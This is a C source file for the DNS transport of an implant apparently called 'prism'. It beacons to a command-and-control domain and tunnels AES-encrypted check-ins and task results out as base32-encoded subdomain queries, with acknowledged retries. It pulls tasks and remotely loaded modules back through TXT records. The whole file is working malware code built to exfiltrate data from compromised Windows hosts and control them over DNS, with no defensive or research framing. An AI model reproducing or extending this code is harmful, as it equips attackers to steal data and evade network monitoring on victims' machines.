#include "../../include/prism.h"
#include <windns.h>
#include <stdio.h>
#pragma comment(lib, "dnsapi.lib")

typedef struct {
    PRISM_CONFIG* cfg;
} DNS_CTX;

static void base32_encode(PBYTE in, DWORD in_len, char* out, DWORD* out_len) {
    static const char alphabet[] = "abcdefghijklmnopqrstuvwxyz234567";
    DWORD i = 0, j = 0, bits = 0, value = 0;
    while (i < in_len) {
        value = (value << 8) | in[i++];
        bits += 8;
        while (bits >= 5) {
            out[j++] = alphabet[(value >> (bits - 5)) & 0x1F];
            bits -= 5;
        }
    }
    if (bits > 0)
        out[j++] = alphabet[(value << (5 - bits)) & 0x1F];
    out[j] = '\0';
    *out_len = j;
}

static DWORD base64_decode(const char* in, DWORD in_len, PBYTE out, DWORD out_max) {
    DWORD decoded_len = out_max;
    if (!CryptStringToBinaryA(in, in_len, CRYPT_STRING_BASE64, out, &decoded_len, NULL, NULL))
        return 0;
    return decoded_len;
}

// DNS exfil: encode data as subdomains of the C2 domain
// Format: <seq>.<encoded_chunk>.data.<c2domain>
//
// The server acknowledges each chunk with an A-record response of 1.2.3.<seq
// low byte>. We verify the ack and retry on mismatch/query failure — without
// this a single dropped UDP datagram silently lost the whole upload.
static BOOL dns_send_chunks(DNS_CTX* ctx, PBYTE data, DWORD data_len, const char* prefix) {
    char encoded[256];
    DWORD encoded_len;
    char query[512];
    DWORD offset = 0;
    DWORD seq = 0;

    while (offset < data_len) {
        DWORD chunk = min(data_len - offset, 30); // 30 bytes -> ~48 base32 chars, fits in label
        base32_encode(data + offset, chunk, encoded, &encoded_len);
        encoded[sizeof(encoded) - 1] = '\0';

        int n = _snprintf(query, sizeof(query), "%lu.%s.%s.%s",
                          seq, encoded, prefix, ctx->cfg->dns_domain);
        if (n < 0 || (DWORD)n >= sizeof(query)) query[sizeof(query) - 1] = '\0';

        // Retry up to 3 times until the server's A-record ack matches our seq.
        BOOL acked = FALSE;
        for (int attempt = 0; attempt < 3 && !acked; attempt++) {
            PDNS_RECORD results = NULL;
            DNS_STATUS status = DnsQuery_A(query, DNS_TYPE_A,
                                           DNS_QUERY_NO_LOCAL_NAME, NULL,
                                           &results, NULL);
            if (status == ERROR_SUCCESS && results) {
                // Server replies 1.2.3.<seq low byte> on success.
                DWORD ip = results->Data.A.IpAddress;
                BYTE last = ((BYTE*)&ip)[3]; // network-order: last octet is byte 3
                if (last == (seq & 0xFF)) acked = TRUE;
                DnsRecordListFree(results, DnsFreeRecordList);
            }
            if (!acked) Sleep(200); // brief back-off before retry
        }

        if (!acked) return FALSE; // chunk delivery failed after retries

        offset += chunk;
        seq++;
    }

    // Sentinel: <seq>.end.<prefix>.<domain>
    int n = _snprintf(query, sizeof(query), "%lu.end.%s.%s", seq, prefix, ctx->cfg->dns_domain);
    if (n < 0 || (DWORD)n >= sizeof(query)) query[sizeof(query) - 1] = '\0';
    PDNS_RECORD results = NULL;
    DnsQuery_A(query, DNS_TYPE_A, DNS_QUERY_NO_LOCAL_NAME, NULL, &results, NULL);
    if (results) DnsRecordListFree(results, DnsFreeRecordList);

    return TRUE;
}

// DNS data retrieval via TXT records
// Query: <seq>.rx.<agent_id_hex>.<c2domain> -> TXT with base64 chunk
static BOOL dns_recv_chunks(DNS_CTX* ctx, const char* prefix, PBYTE* out, DWORD* out_len) {
    DWORD total = 0;
    DWORD capacity = 4096;
    PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);
    if (!buf) return FALSE;

    char query[512];
    DWORD seq = 0;

    for (;;) {
        int n = _snprintf(query, sizeof(query), "%lu.%s.%s", seq, prefix, ctx->cfg->dns_domain);
        if (n < 0 || (DWORD)n >= sizeof(query)) query[sizeof(query) - 1] = '\0';

        PDNS_RECORD results = NULL;
        DNS_STATUS status = DnsQuery_A(query, DNS_TYPE_TEXT, DNS_QUERY_NO_LOCAL_NAME, NULL, &results, NULL);
        if (status != ERROR_SUCCESS || !results) break;

        PDNS_RECORD rec = results;
        BOOL got_end = FALSE;
        while (rec) {
            if (rec->wType == DNS_TYPE_TEXT && rec->Data.TXT.dwStringCount > 0) {
                // TXT record strings are wide under the modern SDK; convert
                // to ACP for the same reason the rest of the file is narrow.
                // The "END" sentinel is a single ASCII word, so a char-by-char
                // compare via a tiny conversion is fine.
                WCHAR* wtxt = rec->Data.TXT.pStringArray[0];
                char txt[256];
                WideCharToMultiByte(CP_ACP, 0, wtxt, -1, txt, sizeof(txt), NULL, NULL);
                DWORD txt_len = (DWORD)strlen(txt);

                if (strcmp(txt, "END") == 0) {
                    got_end = TRUE;
                    break;
                }

                BYTE decoded[256];
                DWORD dec_len = base64_decode(txt, txt_len, decoded, sizeof(decoded));
                if (dec_len > 0) {
                    if (total + dec_len + 1 > capacity) {
                        if (!buf_grow(&capacity, &buf, total + dec_len + 1)) {
                            HeapFree(GetProcessHeap(), 0, buf);
                            DnsRecordListFree(results, DnsFreeRecordList);
                            return FALSE;
                        }
                    }
                    memcpy(buf + total, decoded, dec_len);
                    total += dec_len;
                }
            }
            rec = rec->pNext;
        }
        DnsRecordListFree(results, DnsFreeRecordList);
        if (got_end) break;

        // Safety cap so a malicious resolver can't grow us unbounded.
        if (seq > 4096 || total > MAX_TASK_DATA) break;
        seq++;
    }
    *out = buf;
    *out_len = total;
    return TRUE;
}

static BOOL dns_init(TRANSPORT* t, PRISM_CONFIG* cfg) {
    DNS_CTX* ctx = (DNS_CTX*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(DNS_CTX));
    if (!ctx) return FALSE;
    ctx->cfg = cfg;
    t->ctx = ctx;
    return TRUE;
}

static BOOL dns_checkin(TRANSPORT* t, CHECKIN_DATA* data) {
    DNS_CTX* ctx = (DNS_CTX*)t->ctx;
    PBYTE enc = NULL;
    DWORD enc_len = 0;
    if (!crypto_aes_encrypt(ctx->cfg->key, (PBYTE)data, sizeof(CHECKIN_DATA), &enc, &enc_len))
        return FALSE;

    // Use 8 bytes (16 hex chars) of the agent ID as the DNS session key — a
    // 4-byte prefix has a birthday collision risk across many beacons and
    // would interleave their chunks server-side.
    char prefix[128];
    _snprintf(prefix, sizeof(prefix), "checkin.%02x%02x%02x%02x%02x%02x%02x%02x",
              ctx->cfg->agent_id[0], ctx->cfg->agent_id[1],
              ctx->cfg->agent_id[2], ctx->cfg->agent_id[3],
              ctx->cfg->agent_id[4], ctx->cfg->agent_id[5],
              ctx->cfg->agent_id[6], ctx->cfg->agent_id[7]);
    prefix[sizeof(prefix) - 1] = '\0';

    BOOL ret = dns_send_chunks(ctx, enc, enc_len, prefix);
    HeapFree(GetProcessHeap(), 0, enc);
    return ret;
}

static BOOL dns_get_tasks(TRANSPORT* t, PBYTE* out, DWORD* out_len) {
    DNS_CTX* ctx = (DNS_CTX*)t->ctx;
    char prefix[128];
    _snprintf(prefix, sizeof(prefix), "tasks.%02x%02x%02x%02x%02x%02x%02x%02x",
              ctx->cfg->agent_id[0], ctx->cfg->agent_id[1],
              ctx->cfg->agent_id[2], ctx->cfg->agent_id[3],
              ctx->cfg->agent_id[4], ctx->cfg->agent_id[5],
              ctx->cfg->agent_id[6], ctx->cfg->agent_id[7]);
    prefix[sizeof(prefix) - 1] = '\0';

    PBYTE enc = NULL;
    DWORD enc_len = 0;
    if (!dns_recv_chunks(ctx, prefix, &enc, &enc_len))
        return FALSE;

    if (enc_len == 0) {
        HeapFree(GetProcessHeap(), 0, enc);
        *out = NULL;
        *out_len = 0;
        return TRUE;
    }

    BOOL ret = crypto_aes_decrypt(ctx->cfg->key, enc, enc_len, out, out_len);
    HeapFree(GetProcessHeap(), 0, enc);
    return ret;
}

static BOOL dns_send_result(TRANSPORT* t, RESULT_HEADER* hdr, PBYTE data) {
    DNS_CTX* ctx = (DNS_CTX*)t->ctx;

    // Overflow-checked total — sizeof(RESULT_HEADER) + data_len could wrap.
    if (hdr->data_len > MAX_TASK_DATA) return FALSE;
    SIZE_T total_sz = (SIZE_T)sizeof(RESULT_HEADER) + (SIZE_T)hdr->data_len;
    if (total_sz > MAX_TASK_DATA + sizeof(RESULT_HEADER)) return FALSE;

    PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (DWORD)total_sz);
    if (!buf) return FALSE;

    memcpy(buf, hdr, sizeof(RESULT_HEADER));
    if (data && hdr->data_len > 0)
        memcpy(buf + sizeof(RESULT_HEADER), data, hdr->data_len);

    PBYTE enc = NULL;
    DWORD enc_len = 0;
    if (!crypto_aes_encrypt(ctx->cfg->key, buf, (DWORD)total_sz, &enc, &enc_len)) {
        HeapFree(GetProcessHeap(), 0, buf);
        return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, buf);

    char prefix[128];
    _snprintf(prefix, sizeof(prefix), "result.%02x%02x%02x%02x%02x%02x%02x%02x",
              ctx->cfg->agent_id[0], ctx->cfg->agent_id[1],
              ctx->cfg->agent_id[2], ctx->cfg->agent_id[3],
              ctx->cfg->agent_id[4], ctx->cfg->agent_id[5],
              ctx->cfg->agent_id[6], ctx->cfg->agent_id[7]);
    prefix[sizeof(prefix) - 1] = '\0';

    BOOL ret = dns_send_chunks(ctx, enc, enc_len, prefix);
    HeapFree(GetProcessHeap(), 0, enc);
    return ret;
}

static BOOL dns_fetch_module(TRANSPORT* t, const char* name, PBYTE* out, DWORD* out_len) {
    DNS_CTX* ctx = (DNS_CTX*)t->ctx;
    char prefix[160];
    _snprintf(prefix, sizeof(prefix), "mod.%s.%02x%02x%02x%02x%02x%02x%02x%02x", name,
              ctx->cfg->agent_id[0], ctx->cfg->agent_id[1],
              ctx->cfg->agent_id[2], ctx->cfg->agent_id[3],
              ctx->cfg->agent_id[4], ctx->cfg->agent_id[5],
              ctx->cfg->agent_id[6], ctx->cfg->agent_id[7]);
    prefix[sizeof(prefix) - 1] = '\0';

    PBYTE enc = NULL;
    DWORD enc_len = 0;
    if (!dns_recv_chunks(ctx, prefix, &enc, &enc_len))
        return FALSE;

    BOOL ret = crypto_aes_decrypt(ctx->cfg->key, enc, enc_len, out, out_len);
    HeapFree(GetProcessHeap(), 0, enc);
    return ret;
}

static void dns_cleanup(TRANSPORT* t) {
    if (t->ctx) {
        HeapFree(GetProcessHeap(), 0, t->ctx);
        t->ctx = NULL;
    }
}

BOOL transport_dns_create(TRANSPORT* t) {
    t->type         = TRANSPORT_DNS;
    t->init         = dns_init;
    t->checkin      = dns_checkin;
    t->get_tasks    = dns_get_tasks;
    t->send_result  = dns_send_result;
    t->fetch_module = dns_fetch_module;
    t->cleanup      = dns_cleanup;
    t->ctx          = NULL;
    return TRUE;
}
